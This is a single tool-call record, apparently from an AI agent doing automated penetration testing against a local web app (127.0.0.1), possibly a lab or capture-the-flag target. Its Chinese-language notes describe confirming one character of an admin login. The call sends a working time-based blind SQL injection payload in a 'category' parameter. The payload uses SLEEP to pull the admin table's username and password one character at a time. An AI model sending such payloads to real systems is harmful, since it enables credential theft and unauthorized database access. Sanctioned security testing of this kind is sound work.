# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 确认第4字符是否为i(105)以完成'admin'前缀验证

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第4字符确认为i(105), 否则需重新二分","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),4,1))=105,SLEEP(3),0)-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 20, \"url\": \"http://127.0.0.1:32843/index.php\"}","human_readable_thought":"确认第4字符是否为i(105)以完成'admin'前缀验证","identifier":"sqli_time_blind_char4_i_confirm","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

